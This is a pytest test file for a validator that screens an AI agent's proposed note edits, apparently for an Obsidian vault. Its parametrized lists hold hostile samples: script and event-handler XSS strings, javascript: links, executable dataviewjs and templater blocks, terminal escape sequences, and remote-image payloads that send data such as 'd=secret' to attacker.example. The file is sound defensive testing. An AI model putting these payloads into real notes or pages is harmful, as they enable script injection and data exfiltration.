"""Proposal shape, runner-field replacement, path rules, executable-content refusal and limits. Invented data only."""

import pytest

from midstory.errors import ProposalError
from midstory.names import match_name
from midstory.proposal import (
    MAX_BODY,
    MAX_OP_BYTES,
    MAX_OPS,
    MAX_TITLE,
    MAX_TOTAL_BYTES,
    Op,
    Proposal,
    agent_schema,
    validate,
)


def prop(*ops, notes=(), **kw):
    data = {"summary": "File a note", "ops": [dict(o) for o in ops], "notes_for_user": list(notes), "sources": []}
    data.update(kw)
    return Proposal.from_agent(data, "20261202T121503Z-3f9a0c1e", "meeting-notes")


def create(path="Meetings/a.md", content="Hello, Pat Example.\n", **kw):
    return {"op": "create", "path": path, "content": content, "why": "test", **kw}


def bad(p, **kw):
    with pytest.raises(ProposalError):
        validate(p, **kw)


def test_valid_proposal_passes():
    validate(prop(create(), {"op": "append", "path": "Daily/2026-12-02.md", "content": "- x", "why": "y",
                             "under": "## Meetings", "create_if_missing": True}))


def test_from_agent_discards_runner_fields():
    data = {
        "schema": "evil/9", "run_id": "mine", "module": "other", "summary": "s",
        "ops": [{"op": "replace", "path": "People/Pat Example.md", "content": "x", "why": "w", "base": "f" * 64},
                {"op": "append", "path": "People/Sam Example.md", "content": "x", "why": "w", "base": "a" * 64}],
        "notes_for_user": [], "sources": [],
    }
    p = Proposal.from_agent(data, "RUN", "mod")
    assert (p.schema, p.run_id, p.module) == ("midstory.proposal/1", "RUN", "mod")
    assert [o.base for o in p.ops] == [None, None]
    p = Proposal.from_agent(data, "RUN", "mod", bases={"people/pat example.md": "b" * 64, "People/Sam Example.md": "c" * 64})
    assert [o.base for o in p.ops] == ["b" * 64, None]  # only replace ops take a base


def test_load_and_to_dict_round_trip():
    p = prop({"op": "replace", "path": "People/Pat Example.md", "content": "x", "why": "w"})
    p = Proposal.from_agent(p.to_dict(), "R", "m", bases={"People/Pat Example.md": "d" * 64})
    again = Proposal.load(p.to_dict())
    assert again == p and again.ops[0].base == "d" * 64
    with pytest.raises(ProposalError):
        Proposal.load({**p.to_dict(), "schema": "midstory.proposal/2"})
    with pytest.raises(ProposalError):
        Proposal.load({"ops": []})


def test_agent_schema_has_no_runner_fields():
    s = agent_schema()
    assert set(s["properties"]) == {"summary", "ops", "notes_for_user", "sources"}
    item = s["properties"]["ops"]["items"]["properties"]
    assert set(item) == {"op", "path", "content", "why", "under", "create_if_missing"}
    assert not {"schema", "run_id", "module", "base"} & (set(s["properties"]) | set(item))


@pytest.mark.parametrize(
    "path",
    ["", "/abs.md", "a/../b.md", "../b.md", "a//b.md", "a/b.md/", "a\\b.md", "a/.hidden/b.md", ".b.md", "a/b.txt", "a/b",
     "a/b\x00.md", "a/b\n.md", "a/b\x7f.md", "a/.md"],
)
def test_bad_paths(path):
    bad(prop(create(path=path)))


@pytest.mark.parametrize("name", ["CLAUDE.md", "claude.MD".replace("MD", "md"), "Claude.Local.md", "agents.md", "GeMiNi.md", "skill.md"])
def test_refused_names_any_case_any_folder(name):
    bad(prop(create(path=name)))
    bad(prop(create(path=f"Meetings/deep/{name}")))


def test_refused_name_must_be_whole_name():
    validate(prop(create(path="Meetings/My CLAUDE.md notes.md")))
    validate(prop(create(path="Meetings/NotCLAUDE.md")))


def test_op_kind_and_field_rules():
    bad(prop({"op": "delete", "path": "a.md", "content": "", "why": ""}))
    bad(prop(create(under="## Log")))
    bad(prop(create(create_if_missing=True)))
    bad(prop({"op": "replace", "path": "a.md", "content": "", "why": "", "create_if_missing": True}))
    bad(prop({"op": "append", "path": "a.md", "content": "", "why": "", "under": "not a heading"}))
    bad(prop({"op": "append", "path": "a.md", "content": "", "why": "", "under": "## Log\n- x"}))
    bad(prop({"op": "append", "path": "a.md", "content": "", "why": "", "under": "##"}))
    bad(prop(create(content=5)))
    bad(prop(create(create_if_missing="yes", op="append")))
    bad(prop(create(), summary=7))


EXECUTABLE = [
    "```dataviewjs\ndv.list([])\n```",
    "~~~DataviewJS\nx\n~~~",
    "```js-engine\nx\n```",
    "```templater\nx\n```",
    "```run-python\nx\n```",
    "  ```Run-Shell extra words\nx\n```",
    "- ```dataviewjs\n  dv.paragraph('ran')\n  ```",
    "1. ```dataviewjs\n   dv.paragraph('ran')\n   ```",
    "> - ```dataviewjs\n>   dv.paragraph('ran')\n>   ```",
    "- * 2) ~~~templater\n  x\n  ~~~",
    "intro\r```dataviewjs\rdv.paragraph(1)\r```\r",
    "```datacorejs\nx\n```",
    "```datacorejsx\nx\n```",
    "```datacorets\nx\n```",
    "```meta-bind-js-view\nx\n```",
    "```js\nx\n```",
    "```{dataviewjs}\nx\n```",
    "```button\nname Run\n```",
    "Total: `$= dv.pages().length`",
    "Name <% tp.date.now() %>",
    "<script>alert(1)</script>",
    "<SCRIPT src=x>",
    "<iframe src='x'></iframe>",
    "<object data=x>",
    "<embed src=x>",
    '<a href="x" onclick="steal()">hi</a>',
    "<img src=x onerror=steal()>",
    "![chart](http://example.com/a.png)",
    "![chart](HTTPS://example.com/a.png)",
    "![chart](<https://example.com/a.png>)",
    "![chart][r]\n\n[r]: https://example.com/a.png",
    "![r]\n\n[R]: http://example.com/a.png",
    "![r][]\n\n[r]: <http://example.com/a.png>",
    "![a [b] c](https://attacker.example/p.png?d=secret)",
    "![a\\]b](https://attacker.example/p.png?d=secret)",
    "![x][b  c]\n\n[b c]: https://attacker.example/p.png",
    "![x][B C]\n\n[b\tc]: https://attacker.example/p.png",
    "![a [b] c][x]\n\n[x]: https://attacker.example/p.png",
    "![x]\n\n> > > > > > > > > > [x]: https://attacker.example/p.png",
    '<img alt="x" src="https://example.com/a.png">',
    "[x](file:///example/notes.md)",
    "[x](<FILE:///example/notes.md>)",
    "[x](obsidian://open?vault=example)",
    "[x](javascript:alert(1))",
    "[x](JavaScript:alert(1))",
    "[x][r]\n\n[r]: javascript:alert(1)",
    "[x][r]\n\n[r]: <obsidian://open>",
    "<file:///example/notes.md>",
]


@pytest.mark.parametrize("text", EXECUTABLE)
def test_executable_content_refused(text):
    bad(prop(create(content=f"Intro\n\n{text}\n\nOutro\n")))
    bad(prop(create(), notes=[{"title": "T", "body": text}]))
    bad(prop(create(), notes=[{"title": text, "body": "b"}]))
    validate(prop(create(content=f"Intro\n\n{text}\n")), untrusted=False)


def test_plain_content_allowed():
    ok = (
        "A [link](https://example.com/page) and <https://example.com> and [[Pat Example]] and ![[local image.png]].\n"
        "```text\nprint(1)\n```\nInline `code` and `$5` and [ref][r].\n\n[r]: https://example.com\n"
    )
    validate(prop(create(content=ok)))


@pytest.mark.parametrize("lang", ["", "text", "markdown", "json", "yaml", "TEXT", "diff", "csv", "toml"])
def test_plain_code_blocks_allowed(lang):
    validate(prop(create(content=f"- Steps:\n  ```{lang}\n  x = 1\n  ```\n\n```{lang}\nx\n```\n")))


ESC = "\x1b]52;c;c2VjcmV0\x07\x1b[2J"


def test_control_characters_are_refused():
    bad(prop(create(content=f"Hi {ESC}\n")))
    bad(prop(create(content="Hi \x9b2J\n")))
    bad(prop(create(content="Hi \x7f\n")))
    bad(prop(create(why=f"because {ESC}")))
    bad(prop({"op": "append", "path": "Daily/a.md", "content": "x", "why": "y", "under": "## Log\x9b"}))
    bad(prop(create(), summary=f"File {ESC}"))
    bad(prop(create(), summary="File\na note"))
    bad(prop(create(path="Meetings/a\x9b.md")))
    bad(prop(create(path="Meetings/a\x1b.md")))
    bad(prop(create(content=f"Hi {ESC}\n")), untrusted=False)
    validate(prop(create(content="Tab\there\r\nand\nnewlines\n")))


def test_limits():
    validate(prop(*[create(path=f"a/{i}.md") for i in range(MAX_OPS)]))
    bad(prop(*[create(path=f"a/{i}.md") for i in range(MAX_OPS + 1)]))
    validate(prop(create(content="x" * MAX_OP_BYTES)))
    bad(prop(create(content="x" * (MAX_OP_BYTES + 1))))
    bad(prop(create(content="é" * (MAX_OP_BYTES // 2 + 1))))  # counted in bytes
    per_op = MAX_OP_BYTES
    n = MAX_TOTAL_BYTES // per_op
    ops = [create(path=f"a/{i}.md", content="x" * per_op) for i in range(n)]
    ops.append(create(path="a/last.md", content="x" * (MAX_TOTAL_BYTES - n * per_op)))
    validate(prop(*ops))
    ops.append(create(path="a/over.md", content="x"))
    bad(prop(*ops))


def test_notes_for_user_limits():
    note = {"title": "t" * (MAX_TITLE - 1), "body": "b" * (MAX_BODY - 1)}
    validate(prop(create(), notes=[note] * 3))
    bad(prop(create(), notes=[note] * 4))
    bad(prop(create(), notes=[{**note, "title": "t" * MAX_TITLE}]))
    bad(prop(create(), notes=[{**note, "body": "b" * MAX_BODY}]))


def test_hand_built_proposal_with_wrong_types_is_refused():
    good = prop(create())
    bad(Proposal("midstory.proposal/1", "r", "m", "s", ("not an op",)))
    bad(Proposal("midstory.proposal/9", "r", "m", "s"))
    bad(Proposal("midstory.proposal/1", "r", "m", "s", [Op("create", "a.md")]))  # list, not tuple
    assert good.ops


def test_match_name_rules():
    nfc, nfd = "Café.md", "Café.md"
    assert match_name(nfc, [nfd, "other.md"]) == [nfd]
    assert match_name(nfd, [nfc]) == [nfc]
    assert match_name("pat example.md", ["Pat Example.md", "x.md"]) == ["Pat Example.md"]
    assert match_name("Pat.md", ["Pat.md", "PAT.md"]) == ["Pat.md", "PAT.md"]
    assert match_name("New.md", ["Old.md"]) == []
    assert match_name("Straße.md", ["STRASSE.md"]) == ["STRASSE.md"]


HARDENED_BAD = [
    "javascript&#58;alert(1)",
    "&lt;script&gt;alert(1)&lt;/script&gt;",
    "click JAVASCRIPT:alert(1) now",
    "see obsidian://open?vault=example",
    "plain file:///example/notes.md text",
    "java\nscript:alert(1)",
    "<div onmouseover=x>hi</div>",
    "<p style=\"color:red\">hi</p>",
    '<a href="javascript:alert(1)">x</a>',
    '<a href="https://example.com" target="_blank">x</a>',
    '<a href="ftp://example.com">x</a>',
    '<a href="//example.com">x</a>',
    "<style>p{}</style>",
    "<form>x</form>",
    "<svg></svg>",
    "<img>",
    "<iframe></iframe>",
    "<meta>",
    "<input>",
    "<video>",
]


@pytest.mark.parametrize("text", HARDENED_BAD)
def test_hardened_content_refused(text):
    bad(prop(create(content=f"Intro\n\n{text}\n")))


@pytest.mark.parametrize(
    "text",
    [
        "the file: budget is open",
        "Tools in Obsidian:\n- Dataview\n- Tasks",
        "Notes on JavaScript:\nit is a language",
        "javascript: the language",
        "obsidian: a note app",
        "line one<br>line two and <b>bold</b> and <inaudible>",
        '<a href="https://example.com/x">x</a> and <a href="mailto:pat@example.com">m</a> and <a href="notes/a.md">r</a>',
        "Use &amp; and &lt;3 freely, and <https://example.com>.",
    ],
)
def test_hardened_prose_stays_allowed(text):
    validate(prop(create(content=f"Intro\n\n{text}\n")))


def test_content_check_is_fast_on_hostile_input():
    import time

    from midstory.proposal import executable_problem

    for text in ["<a " * 60000, '<a b="' * 20000, "`" * 100000, "![x](" * 30000, "<img " * 30000]:
        start = time.monotonic()
        executable_problem(text)
        assert time.monotonic() - start < 2.0


def test_notes_for_user_get_the_control_character_check():
    note = {"title": "Fine", "body": "Line one\nLine two\twith a tab\r\n"}
    validate(prop(create(), notes=[note]))
    bad(prop(create(), notes=[{**note, "title": f"Look {ESC}[2J"}]))
    bad(prop(create(), notes=[{**note, "title": "Two\nlines"}]))
    bad(prop(create(), notes=[{**note, "body": f"Hello {ESC}[2J"}]))
    bad(prop(create(), notes=[{**note, "body": "Hi \x9b2J"}]), untrusted=False)


# ---------------------------------------------------------------- remote images by shape (review 2, findings 1 and 8)

REMOTE_IMAGE_BYPASSES = [
    "![a][r]\n\n- [r]: https://attacker.example/p.png\n",
    "![a][r]\n\n1. [r]: https://attacker.example/p.png\n",
    "![a][r\\]]\n\n[r\\]]: https://attacker.example/p.png\n",
    "![a][r x]\n\n[r\nx]: https://attacker.example/p.png\n",
    "![[x]](https://attacker.example/p.png)",
    "![[x]][r]\n\n[r]: //attacker.example/p.png\n",
]


@pytest.mark.parametrize("text", REMOTE_IMAGE_BYPASSES)
def test_remote_image_shapes_are_refused(text):
    from midstory.proposal import executable_problem

    assert executable_problem(text)
    bad(prop(create(content=text)))


def test_local_images_and_wiki_embeds_stay_allowed():
    validate(prop(create(content="![photo](photo.png) and ![[note name]] and ![[a.png|200]]\n")))
    validate(prop(create(content="See [docs](https://example.com/docs) and ![[x]]\n")))


@pytest.mark.parametrize("body", ['A@{ img: "https://attacker.example/p.png" }', 'click A "https://attacker.example/"'])
def test_mermaid_blocks_are_refused(body):
    bad(prop(create(content=f"```mermaid\ngraph TD\n{body}\n```\n")))


@pytest.mark.parametrize("lang", ["dataview", "dataviewjs", "python", "bash", "sh", "sql", "html", "mermaid", "tasks"])
def test_code_languages_outside_the_text_only_list_are_refused(lang):
    bad(prop(create(content=f"```{lang}\nx\n```\n")))


def test_agent_schema_caps_the_summary_below_the_validator_limit():
    from midstory.proposal import MAX_SUMMARY
    assert agent_schema()["properties"]["summary"]["maxLength"] == MAX_SUMMARY - 1
